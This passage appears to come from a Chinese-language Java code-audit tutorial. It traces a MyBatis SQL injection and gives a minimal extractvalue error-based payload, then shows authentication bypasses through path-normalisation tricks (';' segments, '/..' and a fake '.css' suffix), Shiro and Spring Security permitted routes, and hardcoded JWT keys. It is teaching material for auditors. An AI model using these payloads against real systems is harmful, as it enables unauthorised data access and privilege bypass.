这里field参数存在sql注入，但当前sql片段是被其他引用的，需要先找到是在哪里引用然后继续向上跟

![image](/img/java-audit/image-20261209-2330-132.png)

找到一个引用

![image](/img/java-audit/image-20261209-2330-133.png)

接口定义与实现

![image](/img/java-audit/image-20261209-2330-134.png)

![image](/img/java-audit/image-20261209-2330-135.png)

调用

这里因为orderby可控，对其进行了sql注入过滤，但对field没有进行过滤

![image](/img/java-audit/image-20261209-2330-136.png)

![image](/img/java-audit/image-20261209-2330-137.png)

这里需要传入sqlwhere这个集合，并且包含el=eq和field=xxx这两个参数

![image](/img/java-audit/image-20261209-2330-138.png)

这里参数传递主要依靠@ModelAttribute这个注解

![image](/img/java-audit/image-20261209-2330-139.png)

![image](/img/java-audit/image-20261209-2330-140.png)

需要传递的参数为sqlwhere，该属性在DictEntity的父类BaseEntity中，且sqlwhere是一个list，传递需要这样

```
[
 {"field":"dict_enable","value":"1","el":"eq"}
]
```

![image](/img/java-audit/image-20261209-2330-141.png)

最小poc

sqlWhere=[{"field":"extractvalue(0x7e,concat(0x7e,(database())))","el":"eq"}]

![image](/img/java-audit/image-20261209-2330-142.png)

其他路由

/cms/category/list

![image](/img/java-audit/image-20261209-2330-143.png)

#### 某论坛

注解类型的mybatis，其中方法名为selectByType

![image](/img/java-audit/image-20261209-2330-144.png)

直接传参就可以注入

![image](/img/java-audit/image-20261209-2330-145.png)

## 鉴权

### 判断鉴权方式

1、搜索类别：业务关键字&相关操作类&封装关键字

2、功能点也适用，直接找鉴权技术特征目录进行代码追溯

-找有没有Interceptor，拦截器里有没有鉴权

-找有没有Filter，过滤器里有没有鉴权

-找有没有Shiro，看版本及里面的逻辑配置

-找有没有Jwt，看后面写的四个方向确定

-找以上都没有，看看是不是自写代码逻辑鉴权，查看是否存在未调用校验逻辑。自写鉴权逻辑如下:

![image](/img/java-audit/image-20261209-2330-146.png)

### 自实现权限校验（filter）

一个web请求从发送到收回，接受顺序是

（waf如果有）->中间件->filter->servlet
如果说这个过程中对于路径规范化处理逻辑不同，则会造成漏洞，进而绕过一些特殊权限校验

1、 waf层面，waf会先于整个服务器接收到请求，但是如果存在路径处理不规范，则可造成访问绕过

如：/.git/123访问会被拦截

/.git/;/123不符合正则匹配规则，绕过waf限制。

2、 在中间件层面，tomcat会进行路径规范化处理，使得路径为/xxx/xxx/xx这样的样式

3、 其中在filter中，如果用危险函数request.getRequestURI()对路径进行获取并进行白名单判断，则存在绕过风险。

它看到的可能是 /public/;/../admin;index.css。它比对后缀发现是 .css，于是白名单放行。最终在servlet访问到路由是经过规范化处理的/admin

其中如果用函数getServletPath就不会存在该问题，调用该函数后会自动进行规范化处理

绕过案例：

直接访问会302跳转会原始页面

![image](/img/java-audit/image-20261209-2330-147.png)

![image](/img/java-audit/image-20261209-2330-148.png)

![image](/img/java-audit/image-20261209-2330-149.png)

tomcat处理/dataSetParam/verification/;swagger-ui变为/dataSetParam/verification，而getRequestURI() 获取到的是原本不变的，因此可以绕过filter，但是路由映射用（servlet）的又是tomcat处理的结果，所以导致这个差异解析能进行权限绕过

### 第三方组件shiro鉴权

全局搜索发现存在shiro组件

![image](/img/java-audit/image-20261209-2330-150.png)

查看shiro配置文件，发现存在/comment路径的放权

因此直接去找comment下的路由进行测试

直接查看所有评论

![image](/img/java-audit/image-20261209-2330-151.png)

根据id直接进行删除

![image](/img/java-audit/image-20261209-2330-152.png)

![image](/img/java-audit/image-20261209-2330-153.png)

构造请求

![image](/img/java-audit/image-20261209-2330-154.png)

![image](/img/java-audit/image-20261209-2330-155.png)

### SpringSecurity鉴权

// 方式1：完全忽略（不经过Security过滤器链）

web.ignoring().antMatchers("/css/", "/js/");

// 方式2：通过permitAll()放行（经过过滤器链但无需认证）

http.authorizeRequests().antMatchers("/public/**").permitAll();.permitAll()

能访问的就可以访问，不能访问的也绕不过去

因此审计时候重点寻找这两类路由

这里druid路径下的路由均为未授权

![image](/img/java-audit/image-20261209-2330-156.png)

### JWT

前两个黑盒测试，后两个白盒

![image](/img/java-audit/image-20261209-2330-157.png)

硬编密钥，一般存在在application.properties中

![image](/img/java-audit/image-20261209-2330-158.png)

## JAVA路由与传参

Servlet主要负责接收处理请求、协同调度功能以及响应数据

Servlet的请求和响应流程

tomcat接收到请求后,会将请求报文的信息转换一个HttpServletRequest对象

该对象中包含了请求中的所有信息（请求行、请求头、请求体）

tomcat同时创建了一个HttpServletResponse对象，该对象用于承装要响应给客户端的信息

该对象后面会被转换成响应的报文（响应行、响应头、响应体）

tomcat根据请求中的资源路径找到对应的servlet，将servlet实例化，调用service方法

同时将HttpServletRequest 和HttpServletResponse对象传入

传参主要有以下几种

参数传参

路由传参

类传参

简单参数传递就比如

```
@RequestMapping(value = "post",method = RequestMethod.POST)
 public String post(String name){
 return "post请求" + name;
 }
```

路径传参

```
@GetMapping("/{id}")
 public String getUserById(@PathVariable Long id) {
 return "User ID: " + id;
 }
```

类传参，传入的是一个类，该类中的属性值会带入后续操作

这里传入user这个类，user类中包含了id等信息。

![image](/img/java-audit/image-20261209-2330-159.png)

![image](/img/java-audit/image-20261209-2330-160.png)

## 审计思路

### 组件分析

获取一套源码时候，可以先看一下readme.md与pom.xml，分析其中的组件信息，判断是否存在历史漏洞

![image](/img/java-audit/image-20261209-2330-161.png)

或者也可以通过项目加载后的左侧外部库进行分析

### 审计思路

危险函数快速定位

通读全篇代码

黑盒中找到功能点，然后再去白盒中查看源码进行分析测试

黑盒白盒可以主要测试以下漏洞点：

白盒演示

SQL注入、fastjson、log4j、SSRF、鉴权等等

黑盒演示

XSS、SSTI、CSRF、越权、文件操作类等等
